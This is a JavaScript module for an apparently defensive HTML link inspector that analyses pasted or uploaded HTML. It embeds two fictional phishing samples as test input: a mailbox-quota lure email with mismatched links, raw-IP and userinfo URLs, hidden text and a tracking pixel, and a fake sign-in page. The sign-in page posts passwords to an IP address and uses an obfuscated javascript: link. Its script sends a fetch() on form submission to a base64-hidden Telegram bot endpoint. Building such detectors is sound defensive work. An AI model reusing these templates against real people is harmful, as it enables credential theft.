import { inspectHtml, MAX_HTML } from "../lib/htmllinks.js";
import { htmlReportPanels, htmlTicket, reportText, summaryText } from "../htmllinks-view.js";
import { $, copyButton, empty, errorBox, h, live, ticketButton } from "../ui.js";

// Fictional samples: .example domains and documentation IP ranges only.
const SAMPLES = {
  email: `<html><body style="font-family:Arial">
<p>Dear customer,</p>
<p>Your mailbox storage is full. Incoming messages for <b>j.doe@corp.example</b> are on hold.</p>
<p><A HREF="https:&#x2F;&#x2F;mail-quota.storage-alerts.example/release?u=j.doe&amp;id=88213"
   style="color:#0563c1">https://mail.corp.example/owa/quota</A></p>
<p>Or review here: <a href='https://portal.corp.example@203.0.113.48/login'>Account portal</a></p>
<p>Track your request: <a href=https://198.51.100.23/status>status page</a></p>
<p><a href="https://corp-it-helpdesk.support-portal.example/ticket">IT Helpdesk</a> · <a href="https://www.corp.example/privacy">Privacy</a></p>
<div style="display:none;font-size:0">Your parcel has shipped. Lorem ipsum benign words to fool filters.</div>
<img src="https://198.51.100.23/t.gif?r=j.doe" width="1" height="1" alt="">
</body></html>`,
  page: `<!DOCTYPE html>
<html><head><title>Sign in to your account</title>
<base href="https://login-secure.verify-session.example/">
<meta http-equiv="refresh" content="300;url=https://www.corp.example/">
<script src="//cdn.verify-session.example/jquery.min.js"></script>
</head><body>
<form id="f" action="https://198.51.100.77/next.php" method="POST">
  <input type="hidden" name="email" value="j.doe@corp.example">
  <input type="password" name="passwd" placeholder="Password">
  <button type="submit">Sign in</button>
</form>
<a href="forgot.html">Forgot password?</a>
<a href="java&#x09;script:document.getElementById('f').submit()">Verify</a>
<a href="https://xn--crp-qpa.example/help">Help</a>
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" style="visibility:hidden"></iframe>
<script>
  var t = atob("aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdA==");
  document.getElementById("f").addEventListener("submit", function (e) { e.preventDefault(); fetch(t, { method: "POST" }); window.location = "https://www.corp.example/"; });
</script>
</body></html>`,
};

let fileLabel = "";

function render() {
  const html = $("#input").value;
  if (!html.trim()) {
    $("#results").replaceChildren(empty("Paste HTML source above, choose an .html file, or load a sample."));
    return;
  }
  const r = inspectHtml(html);
  $("#results").replaceChildren(...[
    h("div.toolbar.top", {}, h("p.hint", {}, [fileLabel, r.title ? `Title: “${r.title}”` : "", summaryText(r)].filter(Boolean).join(" · ")), h("span.spacer"), ticketButton(() => htmlTicket(r, fileLabel)), copyButton(() => reportText(r), "Copy report")),
    r.truncated ? errorBox(`Only the first ${MAX_HTML.toLocaleString()} characters were inspected.`) : null,
    ...htmlReportPanels(r),
  ].filter(Boolean));
}

$("#file").addEventListener("change", async () => {
  const file = $("#file").files[0];
  if (!file) return;
  if (file.size > 25 * 1024 * 1024) {
    $("#results").replaceChildren(errorBox("Files over 25 MB are too large for this tool."));
    return;
  }
  try {
    $("#input").value = await file.text();
    fileLabel = file.name;
    render();
  } catch (err) {
    $("#results").replaceChildren(errorBox(`Could not read the file: ${err.message}`));
  }
});

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample];
    $("#file").value = "";
    fileLabel = "";
    render();
  }),
);
$("#input").addEventListener("input", () => {
  fileLabel = "";
});
live([$("#input")], render, 200);
